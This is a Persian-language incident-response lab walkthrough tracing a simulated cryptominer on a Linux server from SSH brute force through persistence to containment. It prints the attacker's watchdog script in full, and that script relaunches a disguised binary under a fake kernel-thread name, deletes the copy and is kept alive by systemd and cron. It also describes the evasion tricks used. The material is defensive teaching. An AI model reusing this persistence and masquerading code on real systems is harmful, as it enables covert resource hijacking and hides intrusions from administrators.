cp -a /var/tmp/.font-unix /root/ir/srv-lnx01-20261210/font-unix-copy
cp -a /etc/systemd/system/systemd-network-check.service /usr/lib/systemd/systemd-network-check /root/ir/srv-lnx01-20261210/
crontab -l > /root/ir/srv-lnx01-20261210/root.crontab
cp -a /root/.ssh/authorized_keys /root/ir/srv-lnx01-20261210/root.authorized_keys
journalctl --since "2026-12-10 03:00:00" --until "2026-12-10 06:40:00" -o short-iso-precise --no-pager > /root/ir/srv-lnx01-20261210/journal-0300-0640.txt
cp -a /var/log/audit /var/log/auth.log /var/log/syslog /root/ir/srv-lnx01-20261210/
sha256sum /root/ir/srv-lnx01-20261210/*.* > /root/ir/srv-lnx01-20261210/SHA256SUMS.top
```

- ‏**--collect** : exe، cmdline، environ، maps، status، cgroup، loginuid، fd و ss را با یک manifest از SHA-256 کپی می‌کند.
- ‏**cp -a** : زمان‌ها و مالکیت فایل حفظ می‌شود.
- ‏**journalctl -o short-iso-precise** : زمان با timezone و میکروثانیه. برای timeline لازم است.

ترتیب مهم است.
اول process (فرارترین evidence)، بعد فایل‌ها، بعد لاگ‌ها.
اگر اول `systemctl stop` بزنید، process و socket از بین می‌روند و فقط فایل‌ها می‌مانند.

‏حافظهٔ process را هم می‌شود dump کرد، ولی ابزار و روشش (مثل AVML یا LiME برای کل RAM) جزو فصل‌های DFIR است.
اینجا لازم نیست، چون payload در فایل `.cfg` روی دیسک است.

#### قدم 4 : چه چیزی آن را زنده نگه می‌دارد؟

‏cgroup گفت `systemd-network-check.service`:

```bash
# SRV-LNX01, root shell
systemctl status systemd-network-check.service --no-pager
systemctl cat systemd-network-check.service
dpkg -S /etc/systemd/system/systemd-network-check.service /usr/lib/systemd/systemd-network-check
lsattr /etc/systemd/system/systemd-network-check.service /usr/lib/systemd/systemd-network-check /var/tmp/.font-unix/kswapd0
```

```text
● systemd-network-check.service - Network Connectivity Check
     Loaded: loaded (/etc/systemd/system/systemd-network-check.service; enabled; preset: enabled)
     Active: active (running) since Thu 2026-12-10 03:18:43 UTC; 3h 16min ago
   Main PID: 4230 (systemd-network)
      Tasks: 3 (limit: 2275)
     Memory: 2.1M
        CPU: 3h 16min 21.402s
     CGroup: /system.slice/systemd-network-check.service
             ├─4230 /bin/bash /usr/lib/systemd/systemd-network-check
             ├─4235 [kworker/1:2]
             └─6012 sleep 60

Dec 10 03:18:43 srv-lnx01 systemd[1]: Started systemd-network-check.service - Network Connectivity Check.
# /etc/systemd/system/systemd-network-check.service
[Unit]
Description=Network Connectivity Check
After=network-online.target

[Service]
Type=simple
ExecStart=/usr/lib/systemd/systemd-network-check
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
dpkg-query: no path found matching pattern /etc/systemd/system/systemd-network-check.service
dpkg-query: no path found matching pattern /usr/lib/systemd/systemd-network-check
----i---------e------- /etc/systemd/system/systemd-network-check.service
----i---------e------- /usr/lib/systemd/systemd-network-check
----i---------e------- /var/tmp/.font-unix/kswapd0
```

- ‏**اسم unit** : شبیه unitهای خود systemd (`systemd-networkd`، `systemd-network-generator`) است. چنین unitی در Ubuntu وجود ندارد.
- ‏**Loaded از /etc/systemd/system** : unitهای package در `/usr/lib/systemd/system` هستند. unit در `/etc` یعنی admin یا کسی با دسترسی root آن را گذاشته.
- ‏**CPU: 3h 16min** : ‏systemd مصرف CPU هر unit را با cgroup حساب می‌کند. این خط CPU بالا را مستقیم به این unit وصل می‌کند.
- ‏**CGroup** : هر سه process داخل unit هستند. `sleep 60` یعنی watchdog یک حلقه دارد.
  بسته به نسخهٔ systemd، اسم‌هایی مثل `[kworker/1:2]` ممکن است داخل quote نشان داده شوند.
- ‏**Restart=always** : اگر watchdog را kill کنید، بعد از 30 ثانیه برمی‌گردد.
- ‏**dpkg -S** : هیچ package مالک این دو فایل نیست.
- ‏**lsattr با i** : فایل immutable است. حتی root نمی‌تواند پاکش کند تا `chattr -i` بزند.
  ‏`e` یعنی extents و روی ext4 طبیعی است.

```bash
# SRV-LNX01, root shell
cat /usr/lib/systemd/systemd-network-check
```

```bash
#!/bin/bash
# network connectivity check helper
alive() {
    local pid comm
    read -r pid < /var/tmp/.font-unix/.pid 2>/dev/null || return 1
    read -r comm < /proc/$pid/comm 2>/dev/null || return 1
    [ "$comm" = kswapd0 ]
}
start_one() {
    local now exp
    printf -v now '%(%s)T' -1
    read -r exp < /var/tmp/.font-unix/.t 2>/dev/null || return 0
    [ "$now" -lt "$exp" ] || return 0
    alive && return 0
    cp -f /var/tmp/.font-unix/kswapd0 /dev/shm/kswapd0 2>/dev/null || return 0
    ( exec -a '[kworker/1:2]' /dev/shm/kswapd0 < /var/tmp/.font-unix/.cfg > /dev/null 2>&1 & echo $! > /var/tmp/.font-unix/.pid )
    sleep 1
    rm -f /dev/shm/kswapd0
}
if [ "${1:-}" = "--once" ]; then start_one; exit 0; fi
while [ -f /var/tmp/.font-unix/.t ]; do
    start_one
    sleep 60
done
```

خواندن watchdog سه چیز را می‌گوید:

- هر 60 ثانیه چک می‌کند miner زنده است یا نه. اگر kill کنید، حداکثر یک دقیقه بعد برمی‌گردد.
- حالت `--once` دارد. یعنی جای دیگری هم آن را صدا می‌زند. باید آن «جای دیگر» را پیدا کنیم.
- نسخهٔ اصلی miner در `/var/tmp/.font-unix/kswapd0` است. اسم پوشه از `.font-unix` واقعی در `/tmp` تقلید می‌کند و با نقطه شروع می‌شود تا در `ls` ساده دیده نشود.

```bash
# SRV-LNX01, root shell
ls -la /var/tmp/.font-unix/
cat /var/tmp/.font-unix/config.json
```

```text
total 1440
drwxrwxrwt 2 root root    4096 Dec 10 03:18 .
drwxrwxrwt 9 root root    4096 Dec 10 03:18 ..
-rw-r--r-- 1 root root     323 Dec 10 03:18 .cfg
-rw-r--r-- 1 root root       5 Dec 10 03:18 .pid
-rw-r--r-- 1 root root      11 Dec 10 03:18 .t
-rw-r--r-- 1 root root     226 Dec 10 03:18 config.json
-rwxr-xr-x 1 root root 1446024 Dec 10 03:18 kswapd0
{
  "comment": "BASE-02 LAB SIMULATION - not a real miner configuration",
  "cpu": { "enabled": true, "max-threads-hint": 25 },
  "pools": [ { "url": "10.10.99.5:3333", "user": "LAB-SIMULATION-NOT-A-WALLET", "pass": "x" } ]
}
```

‏config.json شکل config مربوط به XMRig را تقلید می‌کند: بخش cpu و آرایهٔ pools با url، user و pass.
در حادثهٔ واقعی، `user` معمولاً آدرس wallet مهاجم است.
آن را در گزارش بیاورید. برای threat intel و گاهی برای گزارش به pool به کار می‌آید.

#### قدم 5 : بقیهٔ persistence

‏watchdog حالت `--once` داشت. چه کسی آن را صدا می‌زند؟

```bash
# SRV-LNX01, root shell
crontab -l
ls -la /var/spool/cron/crontabs/
grep -rn 'systemd-network-check' /etc/crontab /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/ /var/spool/cron/ 2>/dev/null
journalctl -t CRON --since "2026-12-10 03:00" --no-pager | head -n 3
```

```text
*/10 * * * * /usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1
total 12
drwx-wx--T 2 root crontab 4096 Dec 10 03:18 .
drwxr-xr-x 3 root root    4096 Nov 30 09:12 ..
-rw------- 1 root crontab   75 Dec 10 03:18 root
/var/spool/cron/crontabs/root:1:*/10 * * * * /usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1
Dec 10 03:20:01 srv-lnx01 CRON[4301]: (root) CMD (/usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1)
Dec 10 03:30:01 srv-lnx01 CRON[4512]: (root) CMD (/usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1)
Dec 10 03:40:01 srv-lnx01 CRON[4719]: (root) CMD (/usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1)
```

- ‏**crontab مربوط به root** : هر 10 دقیقه watchdog را یک بار اجرا می‌کند.
  اگر فقط unit را disable کنید، cron حداکثر 10 دقیقه بعد miner را برمی‌گرداند.
- ‏**`>/dev/null 2>&1`** : خروجی دور ریخته می‌شود تا cron ایمیل نفرستد. در crontabهای مهاجم خیلی رایج است.
- ‏**/var/spool/cron/crontabs/root** : مسیر Debian و Ubuntu. در RHEL مسیر `/var/spool/cron/root` است.

حالا اسکریپت hunt را اجرا کنید تا چیزی جا نماند:

```bash
# SRV-LNX01, root shell
bash BASE-02-hunt-persistence.sh --days 2 | grep -E '^\[(HIGH|MED)\]'
```

```text
[HIGH] unit : /etc/systemd/system/systemd-network-check.service (no package) runs /usr/lib/systemd/systemd-network-check, which no package owns either (changed 2026-12-10 03:18:42)
[MED] crontab : /var/spool/cron/crontabs/root (user root, changed 2026-12-10 03:18:43): */10 * * * * /usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1;
[HIGH] crontab : /var/spool/cron/crontabs/root runs /usr/lib/systemd/systemd-network-check, which no package owns (changed 2026-12-10 03:18:43)
[MED] authorized_keys : /root/.ssh/authorized_keys user=root keys=1 changed=2026-12-10 03:18:43
[MED] account : deploy password changed 1 days ago
[MED] sudoers : /etc/sudoers.d/90-deploy: deploy ALL=(ALL) NOPASSWD: ALL
[MED] motd : /etc/update-motd.d/50-motd-news (package base-files) contains: 69:[ -x /usr/bin/wget ] || exit 0 ...
[HIGH] immutable : /etc/systemd/system/systemd-network-check.service flags=----i---------e-------
[HIGH] immutable : /usr/lib/systemd/systemd-network-check flags=----i---------e-------
[HIGH] immutable : /var/tmp/.font-unix/kswapd0 flags=----i---------e-------
[HIGH] binary : /usr/lib/systemd/systemd-network-check recently changed and not owned by a package (2026-12-10 03:18:42)
```

خط به خط:

- ‏**unit و binary** : همان که پیدا کردیم.
- ‏**crontab** : همان. خط MED محتوا را نشان می‌دهد و خط HIGH می‌گوید برنامه‌ای که اجرا می‌کند مال هیچ package نیست.
- ‏**authorized_keys برای root** : چیز جدید.
  ‏root هیچ‌وقت کلید نداشته و حالا یک کلید دارد که امروز 03:18 اضافه شده.
- ‏**account و sudoers** : رمز deploy که دیروز در بخش 3.1 گذاشتیم و قانون بی‌رمز آن.
  این‌ها ریشهٔ مشکل هستند، نه persistence مهاجم.
- ‏**motd** : یک false positive.
  ‏`50-motd-news` مال package `base-files` است و به‌خاطر کلمهٔ wget علامت خورده.
  ‏MED یعنی «نگاه کن»، نه «alert».
- ‏**immutable** : سه فایل با `chattr +i`.

```bash
# SRV-LNX01, root shell
ssh-keygen -lf /root/.ssh/authorized_keys
cat /root/.ssh/authorized_keys
```

```text
256 SHA256:wqGXQa7AfgON4wCFLJ1+Bbzsz2ZioHYoTjMOYawP4E4 root@srv-backup (ED25519)
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBORDjtm4WN26RXbqMNCRSqdRXnP47cYY9zM5Q/C0fMI root@srv-backup
```

‏comment کلید `root@srv-backup` است.
‏comment را هر کسی می‌تواند هر چیزی بنویسد.
در lab سروری به اسم srv-backup وجود ندارد.
در محیط client، از تیم IT بپرسید این کلید مال کیست. اگر کسی نمی‌شناسد، مال مهاجم است.
‏fingerprint را در گزارش بیاورید. با آن می‌شود همین کلید را روی سرورهای دیگر هم پیدا کرد.

#### قدم 6 : مهاجم چطور وارد شد؟

**الف) چه کسی unit را نوشت؟**

```bash
# SRV-LNX01, root shell
ausearch -k base02_persist -f /etc/systemd/system/systemd-network-check.service -i | grep -E '^type=SYSCALL'
```

```text
type=SYSCALL msg=audit(12/10/26 03:18:42.947:48207) : arch=x86_64 syscall=openat success=yes exit=3 a0=AT_FDCWD a1=0x5612c9e3f0a0 a2=O_WRONLY|O_CREAT|O_TRUNC a3=0x1b6 items=2 ppid=4202 pid=4203 auid=deploy uid=root gid=root euid=root suid=root fsuid=root egid=root sgid=root fsgid=root tty=(none) ses=14 comm=bash exe=/usr/bin/bash key=base02_persist
```

- ‏**auid=deploy و uid=root** : کاربر deploy با sudo root شده و فایل را نوشته.
  ‏auid بعد از sudo عوض نمی‌شود. این همان دلیل وجود auid است.
- ‏**ses=14** : شمارهٔ login session. از این به بعد همهٔ کارهای مهاجم را با این عدد پیدا می‌کنیم.
- ‏**ppid=4202** : PID مربوط به sudo.
- ‏**tty=(none)** : session بدون terminal. یعنی `ssh host 'command'`، نه یک shell تعاملی.
- ‏**comm=bash و O_WRONLY|O_CREAT|O_TRUNC** : فایل با redirect در bash نوشته شده (`cat > file`)، نه با ویرایشگر.

**ب) همهٔ کارهای session 14**

```bash
# SRV-LNX01, root shell
ausearch --session 14 --format text | grep -v 'update-motd.d'
```

```text
At 03:18:40 12/10/26 deploy, acting as root, successfully executed /usr/bin/run-parts
At 03:18:41 12/10/26 deploy successfully executed /usr/bin/bash
At 03:18:42 12/10/26 deploy successfully executed /usr/bin/sudo
At 03:18:42 12/10/26 deploy successfully was-authorized deploy using /usr/bin/sudo
At 03:18:42 12/10/26 deploy successfully ran-command bash -s -- --install using /usr/bin/sudo
At 03:18:42 12/10/26 deploy successfully refreshed-credentials root using /usr/bin/sudo
At 03:18:42 12/10/26 deploy successfully started-session ? using /usr/bin/sudo
At 03:18:42 12/10/26 deploy, acting as root, successfully executed /usr/bin/bash
At 03:18:42 12/10/26 deploy, acting as root, successfully executed /usr/bin/mkdir
At 03:18:42 12/10/26 deploy, acting as root, successfully executed /usr/bin/cp
At 03:18:42 12/10/26 deploy, acting as root, successfully opened-file /etc/systemd/system/systemd-network-check.service using bash
At 03:18:42 12/10/26 deploy, acting as root, successfully executed /usr/bin/systemctl
At 03:18:43 12/10/26 deploy, acting as root, successfully executed /usr/bin/systemctl
At 03:18:43 12/10/26 deploy, acting as root, successfully executed /usr/bin/crontab
At 03:18:43 12/10/26 deploy, acting as root, successfully renamed /var/spool/cron/crontabs/tmp.Xb41Qe using /usr/bin/crontab
At 03:18:43 12/10/26 deploy, acting as root, successfully executed /usr/bin/ssh-keygen
At 03:18:43 12/10/26 deploy, acting as root, successfully opened-file /root/.ssh/authorized_keys using bash
At 03:18:43 12/10/26 deploy, acting as root, successfully executed /usr/bin/chattr
At 03:18:43 12/10/26 deploy successfully disposed-credentials root using /usr/bin/sudo
```

شکل این خروجی از اجرای واقعی همین شبیه‌سازی در محیط تست من است.
زمان‌ها با سناریو هماهنگ شده‌اند و خطوط تکراری (مثل چند chmod و cat) حذف شده‌اند.

- ‏**`--format text`** : هر event را به یک جملهٔ انگلیسی تبدیل می‌کند. برای timeline سریع عالی است.
  برای جزئیات (PID، مسیر کامل، key) دوباره `-i` بزنید.
- ‏**run-parts و update-motd.d** : ‏pam_motd در هر login با SSH اسکریپت‌های motd را با root اجرا می‌کند.
  این‌ها مال مهاجم نیستند. آن‌ها را با grep حذف کردیم.
- ‏**ran-command bash -s -- --install** : این record از نوع USER_CMD است که خود sudo به auditd می‌دهد.
  ‏command line کامل sudo را دارد، حتی اگر auth.log پاک شود.
- ‏**`bash -s`** : اسکریپت از stdin آمده. پس متن اسکریپت روی دیسک نیست.
  ‏auditd فقط برنامه‌هایی را که اسکریپت اجرا کرد می‌بیند، نه خود متن را.
- ‏**systemctl دو بار** : یک بار `daemon-reload` و یک بار `enable --now`.
  برای دیدن argumentها: `ausearch --session 14 -x /usr/bin/systemctl -i | grep EXECVE`.
- ‏**نکته** : اجرای miner در این فهرست نیست.
  ‏miner را systemd اجرا کرد، و processهای systemd auid ندارند.

```bash
# SRV-LNX01, root shell
ausearch -k base02_exec -x /dev/shm/kswapd0 -i | grep -E '^type=(SYSCALL|EXECVE)'
```

```text
type=EXECVE msg=audit(12/10/26 03:18:43.684:48262) : argc=1 a0=[kworker/1:2]
type=SYSCALL msg=audit(12/10/26 03:18:43.684:48262) : arch=x86_64 syscall=execve success=yes exit=0 a0=0x560e2bc23d90 a1=0x560e2bc2ae80 a2=0x560e2bc29cd0 a3=0x8 items=2 ppid=1 pid=4235 auid=unset uid=root gid=root euid=root suid=root fsuid=root egid=root sgid=root fsgid=root tty=(none) ses=unset comm=kswapd0 exe=/dev/shm/kswapd0 key=base02_exec
```

‏auid=unset.
اگر فقط به exec مربوط به miner نگاه کنید، هیچ اسمی از deploy نمی‌بینید.
زنجیره این است: miner در cgroup مربوط به unit است، unit را session 14 نوشت، session 14 مال deploy است.

‏`-x /dev/shm/kswapd0` فقط وقتی کار می‌کند که مسیر را بدانید.
اگر نمی‌دانید، `ausearch -k base02_exec -i | grep -E 'exe=/(tmp|var/tmp|dev/shm)/'` بزنید.
‏cron هم هر 10 دقیقه watchdog را با `--once` اجرا می‌کند، ولی چون miner زنده است، watchdog کاری نمی‌کند و exec جدیدی از miner نمی‌بینید.

**ج) session 14 از کجا آمد؟**

```bash
# SRV-LNX01, root shell
journalctl -u systemd-logind --since "2026-12-10 03:00" --until "2026-12-10 03:30" -o short-iso --no-pager
grep -E 'sshd\[4188\]|sudo: +deploy' /var/log/auth.log
```

```text
2026-12-10T03:12:31+00:00 srv-lnx01 systemd-logind[612]: New session 13 of user deploy.
2026-12-10T03:12:31+00:00 srv-lnx01 systemd-logind[612]: Session 13 logged out. Waiting for processes to exit.
2026-12-10T03:12:31+00:00 srv-lnx01 systemd-logind[612]: Removed session 13.
2026-12-10T03:18:40+00:00 srv-lnx01 systemd-logind[612]: New session 14 of user deploy.
2026-12-10T03:18:44+00:00 srv-lnx01 systemd-logind[612]: Session 14 logged out. Waiting for processes to exit.
2026-12-10T03:18:44+00:00 srv-lnx01 systemd-logind[612]: Removed session 14.
2026-12-10T03:18:40.912377+00:00 srv-lnx01 sshd[4188]: Accepted password for deploy from 10.10.99.5 port 52814 ssh2
2026-12-10T03:18:40.915120+00:00 srv-lnx01 sshd[4188]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(uid=0)
2026-12-10T03:18:42.655890+00:00 srv-lnx01 sudo:   deploy : PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash -s -- --install
2026-12-10T03:18:42.657011+00:00 srv-lnx01 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)
2026-12-10T03:18:43.861503+00:00 srv-lnx01 sudo: pam_unix(sudo:session): session closed for user root
2026-12-10T03:18:44.102771+00:00 srv-lnx01 sshd[4188]: pam_unix(sshd:session): session closed for user deploy
```

- ‏**session 13 در 03:12:31** : یک login که در همان ثانیه بسته شد. این hydra است که رمز را تست کرد.
- ‏**session 14 در 03:18:40** : login واقعی مهاجم با رمز پیداشده، شش دقیقه بعد. فقط چهار ثانیه طول کشید.
- ‏**Accepted password... from 10.10.99.5** : احراز هویت با رمز، از segment مربوط به attacker.
- ‏**sudo بدون TTY=** : خط sudo فیلد TTY ندارد، چون session بدون terminal بود.
- ‏**session opened for user root... by deploy(uid=1001)** : sudo بدون پرسیدن رمز root شد، به‌خاطر NOPASSWD.

‏logind وقتی audit فعال است، همان audit session ID را که pam_loginuid ساخته شمارهٔ session می‌کند.
یعنی session 14 در logind همان `ses=14` در auditd و همان عدد `/proc/PID/sessionid` است.
این عدد پل بین journal و auditd است.
این رفتار را از مستندات systemd به یاد دارم و در محیط تست من با systemd واقعی چک نشده. اگر در lab شما فرق داشت، با زمان و PID تطبیق دهید.

**د) قبل از session 13 چه شد؟**

```bash
# SRV-LNX01, root shell
grep -F '10.10.99.5' /var/log/auth.log | grep -E 'sshd\[' | awk '{print $1}' | cut -c1-19 | sort | uniq -c | head -n 3
grep -F '10.10.99.5' /var/log/auth.log | grep -oE 'Failed password for (invalid user )?[^ ]+' | sort | uniq -c | sort -rn
grep -F '10.10.99.5' /var/log/auth.log | grep -E 'Accepted|Invalid user' | head -n 2
grep -F '10.10.99.5' /var/log/auth.log | grep -E 'Accepted'
```

```text
      2 2026-12-10T03:12:07
      4 2026-12-10T03:12:08
      3 2026-12-10T03:12:09
     16 Failed password for deploy
      3 Failed password for invalid user ubuntu1
      3 Failed password for invalid user test
      3 Failed password for invalid user oracle
      3 Failed password for invalid user admin
2026-12-10T03:12:07.204118+00:00 srv-lnx01 sshd[4031]: Invalid user admin from 10.10.99.5 port 52530
2026-12-10T03:12:07.391542+00:00 srv-lnx01 sshd[4033]: Invalid user oracle from 10.10.99.5 port 52534
2026-12-10T03:12:31.522806+00:00 srv-lnx01 sshd[4120]: Accepted password for deploy from 10.10.99.5 port 52688 ssh2
2026-12-10T03:18:40.912377+00:00 srv-lnx01 sshd[4188]: Accepted password for deploy from 10.10.99.5 port 52814 ssh2
```

‏28 تلاش ناموفق در 24 ثانیه، بعد یک Accepted، بعد شش دقیقه سکوت، بعد login دوم.
این الگوی کلاسیک «ابزار رمز را پیدا می‌کند، انسان یا اسکریپت مرحلهٔ دوم بعداً می‌آید» است.

```bash
# SRV-LNX01, root shell
last -n 5 deploy
lastb -n 3
```

```text

wtmp begins Tue Dec  8 03:23:41 2026
deploy   ssh:notty    10.10.99.5       Thu Dec 10 03:12 - 03:12  (00:00)
deploy   ssh:notty    10.10.99.5       Thu Dec 10 03:12 - 03:12  (00:00)
deploy   ssh:notty    10.10.99.5       Thu Dec 10 03:12 - 03:12  (00:00)

btmp begins Tue Dec  8 03:23:41 2026
```

‏`last` برای deploy هیچ خطی ندارد.
هر دو login بدون pty بودند و OpenSSH برای sessionهای بدون pty در wtmp چیزی نمی‌نویسد.
اگر فقط به `last` اعتماد می‌کردید، می‌گفتید «کسی login نکرده».
‏`lastb` تلاش‌های ناموفق را دارد، با `ssh:notty`.
در Debian 13 دستورهای last و lastb دیگر در util-linux نیستند. آنجا از `wtmpdb last` و journal استفاده کنید.

**هـ) ترافیک به pool**

روی attacker، فایل `~/pool-capture.txt` این را دارد:

```text
{"id":1,"jsonrpc":"2.0","method":"login","params":{"login":"LAB-SIMULATION-NOT-A-WALLET","pass":"x","agent":"LAB-SIMULATION/0.0"}}
```

اگر Security Onion روشن باشد و `BASE-02/BASE-02-suricata.rules` را بارگذاری کرده باشید، sid 1020001 روی همین اتصال alert می‌دهد (افزوده 4).
‏poolهای واقعی اغلب TLS دارند و این rule آن‌ها را نمی‌بیند. آنجا به DNS، JA3/JA4 و مقصدهای شناخته‌شده تکیه کنید.

#### قدم 7 : ‏alertهایی که باید زودتر دیده می‌شد

‏query در Wazuh dashboard (Threat Hunting، بازهٔ 2026-12-10 03:00 تا 04:00 UTC):

```text
agent.name:"srv-lnx01" and rule.level >= 8
```

‏dashboard زمان را با timezone مرورگر نشان می‌دهد. اگر مرورگر روی تهران است، 03:18 UTC را 06:48 می‌بینید.

| زمان UTC | rule | level | چه گفت |
|---|---|---|---|
| 03:12:09 | 5712 | 10 | ‏brute force با کاربرهای ناموجود از 10.10.99.5 |
| 03:12:19 | 5763 | 10 | ‏brute force روی deploy |
| 03:12:31 | 40112 | 12 | ‏login موفق بعد از brute force (پنجرهٔ 240 ثانیه) |
| 03:18:40 | 100220 | 12 | ‏login موفق از همان IP در پنجرهٔ یک‌ساعته. 40112 اینجا دیگر match نمی‌کند |
| 03:18:42 | 100225 | 8 | ‏sudo مستقیم به shell با `bash -s` |
| 03:18:42 | 100206 | 10 | ‏unit جدید در /etc/systemd/system |
| 03:18:43 | 100204 | 12 | ‏exec با argv[0] شبیه kernel thread از /dev/shm |
| 03:18:43 | 100208 | 8 | تغییر crontab |
| 03:18:43 | 100209 | 12 | تغییر `/root/.ssh` |
| 03:18:43 | 100240 | 10 | ‏FIM: authorized_keys تغییر کرد |
| 03:18:43 | 100205 | 8 | ‏chattr با +i |
| 03:23:xx | 100232 | 13 | ‏proc-triage : FAKE_KTHREAD |
| 03:23:xx | 100231 | 12 | ‏proc-triage : DELETED_EXE |
| 03:23:xx | 100230 | 10 | ‏proc-triage : HIGHCPU |

چند نکته دربارهٔ این جدول:

- ‏rule 100220 برای 03:18:40 و 100221 (password login از بیرون 10.10.10.0/24) هر دو روی همان event قابل match هستند.
  ‏Wazuh برای هر event فقط یک rule را گزارش می‌کند. کدام یک برنده می‌شود به ترتیب ارزیابی ruleها بستگی دارد و من روی manager زنده تستش نکردم.
- ‏alertهای proc-triage هر 300 ثانیه تکرار می‌شوند تا process زنده است. زمان دقیقشان به زمان شروع agent بستگی دارد.
- ‏100233 (TMP_EXE) هم می‌آید.
  اسکریپت برای هر flag یک خط جدا می‌فرستد، پس برای miner چهار alert جدا می‌بینید.

‏**درس** : در این سناریو SIEM همه چیز را دید.
مشکل triage نشدن alertها در ساعت 06:42 تهران بود، نه detection.
اگر alert 40112 در ساعت 03:12 UTC دیده می‌شد، مهاجم قبل از نصب miner متوقف می‌شد.

#### قدم 8 : timeline

| UTC | تهران | رویداد | منبع |
|---|---|---|---|
| 03:12:07 | 06:42:07 | شروع brute force از 10.10.99.5، اول کاربرهای ناموجود | ‏auth.log، Wazuh 5712 |
| 03:12:31 | 06:42:31 | ‏Accepted password برای deploy (hydra)، session 13 | ‏auth.log، logind، Wazuh 40112 |
| 03:18:40 | 06:48:40 | ‏login دوم deploy از 10.10.99.5 port 52814، session 14 | ‏auth.log، logind، Wazuh 100220 |
| 03:18:42 | 06:48:42 | ‏`sudo bash -s -- --install` | ‏auth.log، auditd USER_CMD، Wazuh 100225 |
| 03:18:42 | 06:48:42 | ساخت `/var/tmp/.font-unix`، کپی bash به اسم kswapd0، نوشتن unit و watchdog | ‏auditd ses=14، Wazuh 100206 |
| 03:18:43 | 06:48:43 | ‏`systemctl enable --now`، شروع watchdog با PID 4230 | ‏auditd، journal |
| 03:18:43 | 06:48:43 | ‏exec مربوط به miner با PID 4235 از /dev/shm با argv[0] جعلی | ‏auditd، Wazuh 100204 |
| 03:18:43 | 06:48:43 | ‏crontab مربوط به root، کلید SSH برای root، chattr +i | ‏auditd، journal، FIM، Wazuh 100208، 100209، 100240، 100205 |
| 03:18:44 | 06:48:44 | ‏watchdog کپی /dev/shm/kswapd0 را پاک می‌کند. session 14 بسته می‌شود | ‏auditd، logind |
| 03:20:01 | 06:50:01 | اولین اجرای cron | ‏journal CRON |
| 06:35:00 | 10:05:00 | ‏ticket و شروع investigation | ‏ticket |

#### قدم 9 : ‏ATT&CK v20.1

```mermaid
flowchart LR
    A["T1110.001<br/>Password Guessing"] --> B["T1078.003<br/>Local Accounts"]
    B --> C["T1021.004<br/>SSH"]
    C --> D["T1548.003<br/>Sudo"]
    D --> E["T1059.004<br/>Unix Shell"]
    E --> F["T1543.002 + T1053.003 + T1098.004<br/>persistence"]
    F --> G["T1036.005 + T1036.011 + T1070.004 + T1564.001 + T1222.002<br/>hiding"]
    G --> H["T1496.001<br/>Compute Hijacking"]
```

| قدم | Technique | Tactic |
|---|---|---|
| حدس رمز deploy | T1110.001 Password Guessing | Credential Access |
| ‏login با حساب محلی | T1078.003 Local Accounts | ‏Initial Access، Persistence، Privilege Escalation، Stealth |
| ‏login با SSH | T1021.004 SSH | Lateral Movement |
| ‏sudo بی‌رمز | T1548.003 Sudo and Sudo Caching | ‏Privilege Escalation، Stealth |
| ‏`bash -s` | T1059.004 Unix Shell | Execution |
| ‏unit جعلی | T1543.002 Systemd Service | ‏Persistence، Privilege Escalation |
| ‏crontab مربوط به root | T1053.003 Cron | ‏Execution، Persistence، Privilege Escalation |
| کلید SSH برای root | T1098.004 SSH Authorized Keys | ‏Persistence، Privilege Escalation |
| اسم kswapd0 و unit شبیه systemd | T1036.005 Match Legitimate Resource Name or Location | Stealth |
| ‏argv[0] برابر [kworker/1:2] | T1036.011 Overwrite Process Arguments | Stealth |
| پاک کردن فایل بعد از اجرا | T1070.004 File Deletion | Stealth |
| پوشهٔ مخفی `.font-unix` | T1564.001 Hidden Files and Directories | Stealth |
| ‏chattr +i | T1222.002 Linux and Mac File and Directory Permissions Modification | Defense Impairment |
| مصرف CPU برای mining | T1496.001 Compute Hijacking | Impact |

‏tacticهای این جدول را از STIX نسخهٔ 20.1 خواندم.
در منابع قدیمی‌تر از v19 به‌جای Stealth و Defense Impairment، اسم Defense Evasion را می‌بینید.

#### قدم 10 : ‏containment و eradication

ترتیب:

```mermaid
flowchart LR
    A["1. evidence<br/>(done in step 3)"] --> B["2. cut attacker access"]
    B --> C["3. remove persistence<br/>chattr -i, cron, unit"]
    C --> D["4. kill and delete"]
    D --> E["5. fix root cause"]
    E --> F["6. scope: other hosts"]
```

**1. دسترسی مهاجم را قطع کنید**

اگر مسیر بین segmentها از MikroTik می‌گذرد:

```text
# MikroTik router, terminal (RouterOS v7)
/ip firewall filter add chain=forward src-address=10.10.10.30 dst-address=10.10.99.5 action=drop place-before=0 comment="IR-20261210 SRV-LNX01 to pool"
/ip firewall filter add chain=forward src-address=10.10.99.5 dst-address=10.10.10.30 action=drop place-before=0 comment="IR-20261210 attacker to SRV-LNX01"
/ip firewall filter print where comment~"IR-20261210"
```

- ‏**place-before=0** : قانون را بالای همهٔ قوانین می‌گذارد. بدون آن، یک accept قبلی ممکن است برنده شود.
- ‏**comment** : برای پاک کردن بعد از حادثه و برای گزارش.

بعد روی سرور:

```bash
# SRV-LNX01, root shell
passwd -l deploy
usermod --expiredate 1 deploy
loginctl terminate-user deploy
chage -l deploy | head -n 4
cp -a /root/.ssh/authorized_keys /root/ir/srv-lnx01-20261210/root.authorized_keys.before-removal
sed -i '\|AAAAC3NzaC1lZDI1NTE5AAAAIBORDjtm4WN26RXbqMNCRSqdRXnP47cYY9zM5Q/C0fMI|d' /root/.ssh/authorized_keys
ssh-keygen -lf /root/.ssh/authorized_keys
```

- ‏**passwd -l** : رمز را قفل می‌کند. ولی login با کلید SSH را نمی‌بندد. این را man page خود passwd می‌گوید.
- ‏**usermod --expiredate 1** : حساب را منقضی می‌کند. این جلوی login با کلید را هم می‌گیرد.
- ‏**loginctl terminate-user** : همهٔ sessionهای زندهٔ deploy را می‌بندد.
- ‏**sed با خود کلید** : خط را با بخش base64 کلید پیدا می‌کنیم، نه با comment، چون comment را مهاجم انتخاب کرده و ممکن است روی کلید سالم دیگری هم باشد.
